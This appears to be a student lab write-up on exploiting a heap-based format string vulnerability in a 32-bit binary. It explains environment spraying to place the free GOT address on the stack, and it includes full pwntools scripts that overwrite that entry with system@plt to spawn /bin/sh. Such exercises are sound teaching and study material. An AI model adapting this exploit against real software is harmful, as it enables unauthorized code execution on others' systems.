## Description
So in this case, we have a format string payload that is stored on the heap. We can still abuse the user input to read values from the stack, but in order to control execution, we need to overwrite the GOT entry for `free`. To do that, we need to put its address somewhere on the stack so we can write to it using the `%{idx}$hn` primitive, and adjust it to point to `system@plt`. I tried injecting the address of the GOT entry for `free`, `0x804c008` by putting it into argv and env, but the offset kept varying wildly. I was confused and about to give up, so I decided to use the hint. The hint suggested spraying env with multiple entries. So I did that, and after some painstaking fine tuning, I finally was able to see that most of the time it appears at offset 1050: 
*Script for finding env offset*
```python
#!/usr/bin/env python3

from pwn import *
import sys

context.arch = "x86"
context.bits = 32

DEBUG = '-d' in sys.argv

TARGET = '/home/lab05/fmtstr-heap/target'


SPRAY_LENGTH = 10000

gdbscript=f'''
init-pwndbg 
#b *main+172
ctx --off
b *main+177
c
p/d (**(char***)($ebp-0x4) - $esp)/4
p/d (**(char***)($ebp-0x4) - $esp)/4 + {SPRAY_LENGTH//4}
'''

free_plt = 0x804c008
spray =  b'AAA' 
spray += (b'' + p32(free_plt))*2000
#spray += p32(free_plt)*1000
spray += b'B'*(SPRAY_LENGTH-len(spray))

env={
        'A': spray,
        'TERM': 'tmux-256color'
    }


x = ''
for i in range(200): 
    ix = i+1150
    x += f'{hex(ix)}=0x%{ix}$08x|'

x = x.encode()
print(f"length = {hex(len(x))} out of 0x1001\n remaining = {0x1001 - len(x)} bytes")
print(f"spray of {len(spray)} bytes")

input('press enter to start:')



if DEBUG: 
    p = gdb.debug([TARGET], env=env, gdbscript=gdbscript)
else: 
    p = process([TARGET], env=env)


p.sendline(x)

p.interactive()
```

Once this was working, I then could write the exploit script to do the same exact spray, and then overwrite the got entry with `system@plt` using arbitrary write at offset 1050. I also prepended my format string input with `"/bin/sh #"` so the `#` would cause system to treat the rest of the string as a comment. 
## Exploit

```
#!/usr/bin/env python3

from pwn import *
import sys

context.arch = "x86"
context.bits = 32

DEBUG = '-d' in sys.argv

TARGET = '/home/lab05/fmtstr-heap/target'

SPRAY_LENGTH = 10000
offset_to_plt = 0x47e

gdbscript=f'''
init-pwndbg 
#b *main+172
ctx --off
b *main+177
c
p/d (**(char***)($ebp-0x4) - $esp)/4
p/d (**(char***)($ebp-0x4) - $esp)/4 + {SPRAY_LENGTH//4}
'''

free_plt = 0x804c008
spray =  b'AAA' 
spray += (b'' + p32(free_plt))*2000
#spray += p32(free_plt)*1000
spray += b'B'*(SPRAY_LENGTH-len(spray))

env={
        'A': spray,
        'TERM': 'tmux-256color'
    }



x = f'/bin/sh #'
x += f'%{0x9090-len(x)}d%{offset_to_plt}$hn'
x = x.encode()
print(x)
print(f"length = {hex(len(x))} out of 0x1001\n remaining = {0x1001 - len(x)} bytes")
print(f"spray of {len(spray)} bytes")
input('press enter to start:')

if DEBUG: 
    p = gdb.debug([TARGET], env=env, gdbscript=gdbscript)
else: 
    p = process([TARGET], env=env)


p.sendline(x)

p.interactive()

```
